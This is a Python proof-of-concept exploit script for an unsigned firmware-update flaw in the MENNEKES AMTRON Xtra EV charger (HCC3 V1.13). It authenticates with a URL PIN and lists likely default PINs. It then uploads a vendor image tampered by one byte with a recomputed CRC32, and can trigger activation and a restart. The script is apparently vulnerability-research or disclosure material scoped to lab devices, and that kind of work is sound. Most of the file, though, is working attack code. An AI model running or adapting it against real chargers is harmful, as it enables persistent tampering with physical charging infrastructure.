#!/usr/bin/env python3
"""PoC client for B06-13: MENNEKES AMTRON Xtra (HCC3 V1.13) - unsigned firmware update.

Sends the vendor "Firmware Update" HTTP sequence of the embedded web UI (MHCP API, TCP 25000) with
a TAMPERED copy of the vendor image: one byte of the embedded web page is changed and the CRC32 in
header word 0 is recomputed by the "attacker". The device accepts it (SWStatus OK) and, with
--finish, sets the activation flag and restarts.  Usage against a lab device / the QEMU model only.

    python3 mhcp_update_poc.py --host 127.0.0.1 --port <hostfwd-port> --pin 12345678 \
        --firmware AMTRON_HCC3_1_13_10141.bin [--no-finish] [--keep-crc] [--chunk 512]

--keep-crc : negative control (tamper but leave the stale CRC in word 0 -> "Not validated").
The only gate is the numeric PIN given as the plain-text URL parameter Pin= (403 Forbidden if wrong).
"""
import argparse, base64, hashlib, json, re, socket, struct, sys, time, zlib
from pathlib import Path

def http(port, method, path, body=b'', timeout=15.0):
    """Raw HTTP/1.1 request exactly like the vendor page sends it (Accept/Content-Type JSON)."""
    hdr = ['Host: 192.168.0.100:25000', 'Accept: application/json', 'Connection: close']
    if body: hdr += ['Content-Type: application/json', 'Content-Length: %d' % len(body)]
    req = ('%s %s HTTP/1.1\r\n' % (method, path) + ''.join(h + '\r\n' for h in hdr) + '\r\n').encode() + body
    s = socket.create_connection(('127.0.0.1', port), timeout=timeout); s.settimeout(timeout)
    s.sendall(req); buf = b''
    try:
        while True:
            d = s.recv(65536)
            if not d: break
            buf += d
            head, _, b = buf.partition(b'\r\n\r\n')
            m = re.search(rb'(?im)^content-length:\s*(\d+)', head)
            if m and len(b) >= int(m.group(1)): break
    except socket.timeout:
        pass
    s.close()
    head, _, b = buf.partition(b'\r\n\r\n')
    return head.split(b'\r\n')[0].decode('latin1'), b

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--host', default='127.0.0.1'); ap.add_argument('--port', type=int, required=True)
    ap.add_argument('--pin', default='12345678', help='device PIN (firmware default candidates: 1111, 999999, 12345678)')
    ap.add_argument('--firmware', required=True); ap.add_argument('--chunk', type=int, default=512)
    ap.add_argument('--no-finish', action='store_true'); ap.add_argument('--keep-crc', action='store_true')
    a = ap.parse_args(); P = a.port; pin = a.pin
    def q(path): return '%s?Pin=%s&Date=%d' % (path, pin, int(time.time() * 1000) % 100000000)
    def show(label, st, body): print('%-34s %s  %s' % (label, st, body[:90].decode('latin1', 'replace')))
    st, b = http(P, 'GET', '/MHCP/1.1/QSInfo?Pin=1234&Date=1'); show('QSInfo wrong Pin=1234', st, b)
    st, b = http(P, 'GET', q('/MHCP/1.1/QSInfo')); show('QSInfo Pin=' + pin, st, b)
    if ' 200 ' not in st: sys.exit('PIN rejected (%s)' % st)
    st, b = http(P, 'GET', q('/MHCP/1.0/ValidateSWUpdate')); show('ValidateSWUpdate (idle)', st, b)
    st, b = http(P, 'GET', q('/MHCP/1.0/InitSWUpdate')); show('InitSWUpdate', st, b)
    if b'OK' not in b: sys.exit('init failed')
    time.sleep(1.0)
    orig = Path(a.firmware).read_bytes(); img = bytearray(orig)
    off = img.find(b'<title>MENNEKES AMTRON</title>')
    if off < 0: sys.exit('title string not found - not an HCC3 V1.13 image?')
    img[off + 8] = ord('X')                                   # <title>MENXEKES AMTRON</title>
    S, E = struct.unpack_from('<II', img, 12)
    if not a.keep_crc:
        struct.pack_into('<I', img, 0, zlib.crc32(bytes(img[4:4 + E - S])) & 0xffffffff)
    img = bytes(img)
    print('tampered byte      : file offset %#x (SHA-256 %s -> %s)' % (off + 8, hashlib.sha256(orig).hexdigest()[:16], hashlib.sha256(img).hexdigest()[:16]))
    print('header word0 (CRC32): %08x (vendor) -> %08x ; crc32(payload of tampered image) = %08x' % (
        struct.unpack_from('<I', orig)[0], struct.unpack_from('<I', img)[0], zlib.crc32(img[4:4 + E - S]) & 0xffffffff))
    n = (len(img) + a.chunk - 1) // a.chunk; bad = 0
    for i in range(n):
        body = json.dumps({'Block': base64.b64encode(img[i * a.chunk:(i + 1) * a.chunk]).decode()}, separators=(',', ':')).encode()
        st, b = http(P, 'POST', q('/MHCP/1.0/SendSWBlock'), body)
        if ' 200 ' not in st:
            bad += 1; show('SendSWBlock #%d' % i, st, b)
            if bad > 3: sys.exit('upload aborted')
        if i in (0, n - 1): show('SendSWBlock #%d' % i, st, b)
    print('blocks sent        : %d x %d bytes (%d failed)' % (n, a.chunk, bad))
    st, b = http(P, 'GET', q('/MHCP/1.0/ValidateSWUpdate')); show('ValidateSWUpdate', st, b)
    if a.no_finish: return
    if b'OK' in b:
        st, b = http(P, 'GET', q('/MHCP/1.0/FinishSWUpdate')); show('FinishSWUpdate', st, b)
    else:
        print('(device rejected the image: CRC mismatch - negative control)')

if __name__ == '__main__':
    main()
